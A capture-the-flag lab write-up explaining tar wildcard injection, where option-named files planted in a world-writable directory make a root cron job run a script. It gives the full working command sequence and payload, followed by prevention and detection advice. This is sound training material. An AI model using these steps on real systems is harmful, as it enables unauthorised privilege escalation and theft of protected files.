# Linux Intermediate — Level 35: Wildcard Expansion Flag Abuse

- **Platform:** RedTeamXperience (CICSA V4.INE LITE course)
- **Module:** Part 1: Threats and Vulnerability Management
- **Difficulty / Points:** Medium / 150 pts
- **Date solved:** 2026-12-07
- **Flag:** `CTF{REDACTED}` (flag redacted; copy from the terminal, watch look-alike chars)

## Objective
A root **cron** job archives files every minute with `tar -cf /tmp/backup.tar *` inside the world-writable `/var/spool/backups/`. The shell expands `*` into the filenames **before** `tar` runs, so by planting files whose names are `tar` options, we inject `--checkpoint-action=exec=…` and make root's `tar` execute our script. Goal: read `/root/wildcard_flag.txt`.

## Key concepts
- **Wildcard (`*`) injection:** the shell replaces `*` with the directory's filenames *before* the command executes. A file named `--checkpoint=1` is therefore passed to `tar` as an **option**, not a file.
- **`tar` checkpoint action (GTFOBins):** `--checkpoint=1` fires a checkpoint after 1 record; `--checkpoint-action=exec=<cmd>` runs `<cmd>` at that checkpoint. Together they give arbitrary command execution — here, as **root** (cron).
- **`touch -- "name"`:** the `--` tells `touch` to stop parsing options, so it creates a file whose **literal name** starts with `-`.
- **Why run it as root:** `/root/wildcard_flag.txt` is root-only; you can't `cat` it yourself (Permission denied). Letting root's `tar` run your `shell.sh` means the copy happens with root's privileges.

## The vulnerable cron + script
```
# /etc/cron.d/auto_archiver
* * * * * root /usr/local/bin/auto_archive.sh      # every minute, as root

# /usr/local/bin/auto_archive.sh
#!/bin/bash
cd /var/spool/backups && tar -cf /tmp/backup.tar * 2>/dev/null || true
```
`/var/spool/backups` is `drwxrwxrwx` (world-writable) → any user can plant files there.

## Trail
```
cat /etc/cron.d/auto_archiver ──▶ * * * * * root /usr/local/bin/auto_archive.sh  (every minute)
   │
cat /usr/local/bin/auto_archive.sh ──▶ cd /var/spool/backups && tar -cf /tmp/backup.tar *
   │
plant in /var/spool/backups:
   shell.sh = "cat /root/wildcard_flag.txt > flag.txt ; chmod 644 flag.txt"
   touch -- "--checkpoint=1"
   touch -- "--checkpoint-action=exec=sh shell.sh"
   │
   ├─ wrong turn 1: ran `cat /root/wildcard_flag.txt` as student ──▶ Permission denied
   │                 (that's the point — root must run it, not you)
   ├─ wrong turn 2: created the touch files in ~ (home) instead of /var/spool/backups
   │                 ──▶ tar's `*` never saw them; cd into the folder FIRST
   │
wait ~60s ──▶ root cron runs tar *; the * now includes the option-named files
   │         ──▶ tar hits the checkpoint ──▶ execs `sh shell.sh` as root
   │
cat /var/spool/backups/flag.txt ──▶ CTF{REDACTED} 🎯
```

## Commands and their purpose

| # | Command | Purpose |
|---|---|---|
| 1 | `cat /etc/cron.d/auto_archiver` | Find the schedule (every minute) + the script it runs, as root |
| 2 | `cat /usr/local/bin/auto_archive.sh` | Confirm `tar -cf … *` in `/var/spool/backups` |
| 3 | `ls -la /var/spool/backups` | Confirm the dir is world-writable (`drwxrwxrwx`) |
| 4 | `cd /var/spool/backups` | **Work inside the folder where `*` expands** (the step that was missed first time) |
| 5 | `echo 'cat /root/wildcard_flag.txt > /var/spool/backups/flag.txt; chmod 644 /var/spool/backups/flag.txt' > shell.sh` | Build the payload script |
| 6 | `touch -- "--checkpoint=1"` | Option-named file: enable a checkpoint |
| 7 | `touch -- "--checkpoint-action=exec=sh shell.sh"` | Option-named file: run `sh shell.sh` at the checkpoint |
| 8 | *(wait ~60s)* `cat /var/spool/backups/flag.txt` | Read the flag root copied out for you |

## The payload (`shell.sh`)
```bash
cat /root/wildcard_flag.txt > /var/spool/backups/flag.txt
chmod 644 /var/spool/backups/flag.txt
```

## Evidence
![All four files planted in /var/spool/backups + flag read after cron ran](screenshots/linux-intermediate-level-35-flag.png)

## Mistakes made (and lessons)
- **Ran the payload as myself** (`cat /root/wildcard_flag.txt …`) → `Permission denied`. The exploit only works when **root** runs it; don't test the payload as your own user.
- **Created the `touch` files in the home directory** (prompt showed `~$`) instead of `/var/spool/backups`. `tar`'s `*` only expands in its own working directory, so the trigger files must live **there**. `cd` first, then `touch`.
- The leftover empty `flag.txt` from the failed manual attempt was harmless — root's run (via `>`) overwrote it.

## Takeaways
- **Why it works:** a privileged process (`tar` as root) consumes **attacker-controlled input** — the filenames in a world-writable directory — and `tar` treats option-looking names as real options. Classic **GTFOBins** `tar` privesc.
- **Security angle (blue team):**
  - **Prevention:** never run shell globs over attacker-writable dirs as root. Use `tar ... -- *` or `find . -type f -print0 | tar --null -T -` so filenames can't become options; don't make backup spool dirs world-writable; run backups with least privilege.
  - **Detection:** files named `--checkpoint*` (or any `-`-leading names) appearing in a backup directory; a root `tar`/`cron` process spawning a child shell or writing to unusual paths; FIM on `/var/spool/backups` and `/etc/cron.d`. Sysmon/`auditd` on `execve` with `euid=0` whose parent is `tar`/the cron script.
  - MITRE: **T1053.003** (Scheduled Task/Job: Cron) as the execution vector + **T1059.004** (Unix Shell) for the injected command; privilege escalation via a misconfigured root job.
